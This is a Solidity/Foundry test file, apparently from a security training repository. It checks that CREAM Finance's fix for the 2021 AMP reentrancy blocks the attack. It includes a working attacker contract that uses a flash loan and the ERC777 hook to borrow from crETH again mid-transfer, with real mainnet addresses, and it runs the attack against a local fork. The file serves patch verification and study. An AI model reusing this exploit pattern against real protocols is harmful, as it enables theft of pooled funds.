// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the C.R.E.A.M. Finance AMP cross-market reentrancy (Aug 2021).
//
// The fix (patch/fix.diff) is CREAM's own commit da25143 ("handle erc777"): borrowFresh
// writes accountBorrows[borrower] and totalBorrows BEFORE doTransferOut, instead of after.
// The patched runtime in patch/runtime/<address>.hex is the patched source of the crAMP
// implementation (CCollateralCapErc20Delegate) compiled with the on-chain contract's exact
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code
// the EVM Playground runs in "Patched" mode. The crAMP proxy delegatecalls into it.
//
// Run: _shared/run_poc.sh 2021-08-Cream_exp --match-path test/Cream_patch.sol -vv

interface IERC20Like {
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

interface IWETHLike is IERC20Like {
    function deposit() external payable;
    function withdraw(uint256 wad) external;
}

interface IUniPairLike {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IRouterLike {
    function swapExactTokensForTokens(uint256, uint256, address[] calldata, address, uint256)
        external
        returns (uint256[] memory);
}

interface ICEtherLike {
    function mint() external payable;
    function borrow(uint256 borrowAmount) external returns (uint256);
    function comptroller() external view returns (address);
}

interface ICErc20Like {
    function accrueInterest() external returns (uint256);
    function borrow(uint256 borrowAmount) external returns (uint256);
    function repayBorrow(uint256 repayAmount) external returns (uint256);
    function borrowBalanceStored(address account) external view returns (uint256);
    function totalBorrows() external view returns (uint256);
}

interface IComptrollerLike {
    function enterMarkets(address[] calldata cTokens) external returns (uint256[] memory);
    function getAccountLiquidity(address account) external view returns (uint256, uint256, uint256);
}

interface IERC1820Like {
    function setInterfaceImplementer(address _addr, bytes32 _interfaceHash, address _implementer) external;
}

address constant AMP = 0xfF20817765cB7f73d4bde2e66e067E58D11095C2;
address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant ERC1820 = 0x1820a4B7618BdE71Dce8cdc73aAB6C95905faD24;
address constant UNI_WETH_PAIR = 0xd3d2E2692501A5c9Ca623199D38826e513033a17;
address constant CRETH = 0xD06527D5e56A3495252A528C4987003b712860eE;
address constant CRAMP = 0x2Db6c82CE72C8d7D770ba1b5F5Ed0b6E075066d6; // proxy
address constant CRAMP_IMPL = 0x3C710B981F5Ef28DA1807ce7ED3F2a28580E0754; // CCollateralCapErc20Delegate
address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
bytes32 constant TOKENS_RECIPIENT_INTERFACE_HASH = 0xfa352d6368bbc643bcf9d528ffaba5dd3e826137bc42f935045c6c227bd4c72a;

/// The DeFiHackLabs attack from test/Cream_exp.sol (run inline there), as a standalone
/// contract so it can run against both versions. Same calls and constants; it is the same
/// attack the EVM Playground deploys.
contract CreamAttacker {
    uint256 constant FLASH_AMOUNT = 500 * 1e18;
    uint256 constant FLASH_REPAY = 502 * 1e18;
    uint256 constant AMP_BORROW = 19_480_000_000_000_000_000_000_000; // 19.48M AMP
    uint256 constant REENTRANT_ETH_BORROW = 354 * 1e18;

    address public immutable owner;

    constructor() {
        owner = msg.sender;
    }

    function run() external {
        IERC1820Like(ERC1820).setInterfaceImplementer(address(this), TOKENS_RECIPIENT_INTERFACE_HASH, address(this));
        IUniPairLike(UNI_WETH_PAIR).swap(0, FLASH_AMOUNT, address(this), "0x00");
    }

    function uniswapV2Call(address, uint256, uint256, bytes calldata) external {
        require(msg.sender == UNI_WETH_PAIR, "only flash pair");
        IWETHLike(WETH).withdraw(FLASH_AMOUNT);
        ICEtherLike(CRETH).mint{value: FLASH_AMOUNT}();
        ICEtherLike(CRETH).borrow(1 * 1e18);
        ICErc20Like(CRAMP).accrueInterest();
        ICErc20Like(CRAMP).borrow(AMP_BORROW); // AMP fires tokensReceived below mid-transfer
        IWETHLike(WETH).deposit{value: address(this).balance, gas: 40_000}();
        IERC20Like(AMP).approve(ROUTER, AMP_BORROW * 1000);
        address[] memory path = new address[](2);
        path[0] = AMP;
        path[1] = WETH;
        IRouterLike(ROUTER).swapExactTokensForTokens(AMP_BORROW, 1, path, address(this), block.timestamp);
        IWETHLike(WETH).transfer(UNI_WETH_PAIR, FLASH_REPAY);
        IWETHLike(WETH).transfer(owner, IWETHLike(WETH).balanceOf(address(this)));
    }

    function tokensReceived(bytes4, bytes32, address, address, address, uint256, bytes calldata, bytes calldata)
        external
    {
        ICEtherLike(CRETH).borrow(REENTRANT_ETH_BORROW);
    }

    receive() external payable {}
}

/// An honest AMP borrower whose AMP recipient hook records what crAMP has booked for it
/// at the moment the tokens arrive.
contract HookedBorrower {
    uint256 public debtSeenInHook;
    bool public hookFired;

    function setUp() external payable {
        IERC1820Like(ERC1820).setInterfaceImplementer(address(this), TOKENS_RECIPIENT_INTERFACE_HASH, address(this));
        ICEtherLike(CRETH).mint{value: msg.value}();
        address[] memory markets = new address[](1);
        markets[0] = CRETH;
        IComptrollerLike(ICEtherLike(CRETH).comptroller()).enterMarkets(markets);
    }

    function borrowAmp(uint256 amount) external returns (uint256) {
        return ICErc20Like(CRAMP).borrow(amount);
    }

    function repayAmp(uint256 amount) external returns (uint256) {
        IERC20Like(AMP).approve(CRAMP, amount);
        return ICErc20Like(CRAMP).repayBorrow(amount);
    }

    function tokensReceived(bytes4, bytes32, address, address, address, uint256, bytes calldata, bytes calldata)
        external
    {
        if (msg.sender == AMP) {
            hookFired = true;
            debtSeenInHook = ICErc20Like(CRAMP).borrowBalanceStored(address(this));
        }
    }

    receive() external payable {}
}

contract CreamPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x3c710b981f5ef28da1807ce7ed3f2a28580e0754.hex";
    uint256 constant AMP_BORROW = 19_480_000_000_000_000_000_000_000;

    IComptrollerLike comptroller;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 13_125_070);
        comptroller = IComptrollerLike(ICEtherLike(CRETH).comptroller());
        vm.label(CRETH, "crETH");
        vm.label(CRAMP, "crAMP");
        vm.label(CRAMP_IMPL, "CCollateralCapErc20Delegate");
        vm.label(AMP, "AMP");
    }

    function _applyPatch() internal {
        vm.etch(CRAMP_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attack books 355 ETH + 19.48M AMP of debt against
    /// 500 ETH of crETH collateral, leaves the account in shortfall and keeps ~109 WETH.
    function test_vulnerable_crossMarketBorrowLeavesBadDebt() public {
        uint256 crEthCashBefore = CRETH.balance;
        uint256 crAmpCashBefore = IERC20Like(AMP).balanceOf(CRAMP);
        CreamAttacker attacker = new CreamAttacker();
        attacker.run();

        (, uint256 liquidity, uint256 shortfall) = comptroller.getAccountLiquidity(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker profit (WETH)", IERC20Like(WETH).balanceOf(address(this)), 18);
        emit log_named_decimal_uint("vulnerable: crAMP debt booked (AMP)", ICErc20Like(CRAMP).borrowBalanceStored(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker shortfall (ETH)", shortfall, 18);
        emit log_named_decimal_uint("vulnerable: crAMP AMP cash lost", crAmpCashBefore - IERC20Like(AMP).balanceOf(CRAMP), 18);
        emit log_named_decimal_uint("vulnerable: crETH ETH cash change (+500 minted, -355 borrowed)", CRETH.balance - crEthCashBefore, 18);

        assertGt(IERC20Like(WETH).balanceOf(address(this)), 109 ether, "attacker keeps ~109 WETH");
        assertEq(liquidity, 0);
        assertGt(shortfall, 0, "the account is undercollateralized: bad debt for CREAM");
        assertEq(ICErc20Like(CRAMP).borrowBalanceStored(address(attacker)), AMP_BORROW);
    }

    /// Patched: the reentrant crETH borrow is rejected (the AMP debt is already booked), the
    /// attack cannot repay its flash loan and the whole transaction reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 crEthCashBefore = CRETH.balance;
        uint256 crAmpCashBefore = IERC20Like(AMP).balanceOf(CRAMP);
        uint256 crAmpBorrowsBefore = ICErc20Like(CRAMP).totalBorrows();
        CreamAttacker attacker = new CreamAttacker();

        vm.expectRevert(bytes(""));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker profit (WETH)", IERC20Like(WETH).balanceOf(address(this)), 18);
        emit log_named_decimal_uint("patched: crETH ETH cash", CRETH.balance, 18);
        emit log_named_decimal_uint("patched: crAMP AMP cash", IERC20Like(AMP).balanceOf(CRAMP), 18);
        assertEq(IERC20Like(WETH).balanceOf(address(this)), 0, "no profit");
        assertEq(CRETH.balance, crEthCashBefore, "crETH keeps its ETH");
        assertEq(IERC20Like(AMP).balanceOf(CRAMP), crAmpCashBefore, "crAMP keeps its AMP");
        assertEq(ICErc20Like(CRAMP).totalBorrows(), crAmpBorrowsBefore, "no new crAMP debt");
        assertEq(ICErc20Like(CRAMP).borrowBalanceStored(address(attacker)), 0);
    }

    /// Patched: the same reentrant crETH borrow, isolated from the flash-loan repayment, is
    /// refused by the comptroller because the 19.48M AMP debt is visible inside the hook.
    function test_patched_reentrantBorrowRejectedInsideHook() public {
        _applyPatch();
        HookedBorrower user = new HookedBorrower();
        user.setUp{value: 500 ether}();
        vm.prank(address(user));
        ICEtherLike(CRETH).borrow(1 ether);

        // crAMP borrow of the attack's size; the hook records the debt it sees mid-transfer.
        assertEq(user.borrowAmp(AMP_BORROW), 0, "AMP borrow succeeds");
        assertTrue(user.hookFired());
        emit log_named_decimal_uint("patched: crAMP debt seen inside tokensReceived", user.debtSeenInHook(), 18);
        assertEq(user.debtSeenInHook(), AMP_BORROW, "debt is booked before the AMP is sent");

        // With the AMP debt counted, 354 more ETH from crETH is over the account's limit.
        uint256 ethBefore = address(user).balance;
        vm.prank(address(user));
        uint256 err = ICEtherLike(CRETH).borrow(354 ether);
        (, uint256 liquidity,) = comptroller.getAccountLiquidity(address(user));
        emit log_named_decimal_uint("patched: remaining borrow capacity (ETH)", liquidity, 18);
        emit log_named_uint("patched: crETH.borrow(354 ETH) error code", err);
        assertGt(err, 0, "comptroller rejects the over-limit borrow");
        assertEq(address(user).balance, ethBefore, "no ETH released");
        assertLt(liquidity, 354 ether);
    }

    /// Patched: an honest borrow -> repay round trip on crAMP still works and books the debt.
    function test_patched_borrowAndRepayStillWork() public {
        _applyPatch();
        HookedBorrower user = new HookedBorrower();
        user.setUp{value: 100 ether}();
        uint256 amount = 1_000_000 ether; // 1M AMP (~5.6 ETH at the fork's AMP price)
        ICErc20Like(CRAMP).accrueInterest(); // so totalBorrows only moves by our borrow/repay
        uint256 totalBefore = ICErc20Like(CRAMP).totalBorrows();

        assertEq(user.borrowAmp(amount), 0, "borrow succeeds");
        assertEq(IERC20Like(AMP).balanceOf(address(user)), amount, "AMP received");
        assertEq(ICErc20Like(CRAMP).borrowBalanceStored(address(user)), amount, "debt booked");
        assertEq(ICErc20Like(CRAMP).totalBorrows(), totalBefore + amount, "totalBorrows updated");

        assertEq(user.repayAmp(amount), 0, "repay succeeds");
        emit log_named_decimal_uint("patched: crAMP debt after full repay (same block)", ICErc20Like(CRAMP).borrowBalanceStored(address(user)), 18);
        assertEq(ICErc20Like(CRAMP).borrowBalanceStored(address(user)), 0, "debt repaid");
        assertEq(ICErc20Like(CRAMP).totalBorrows(), totalBefore, "totalBorrows restored");
    }
}
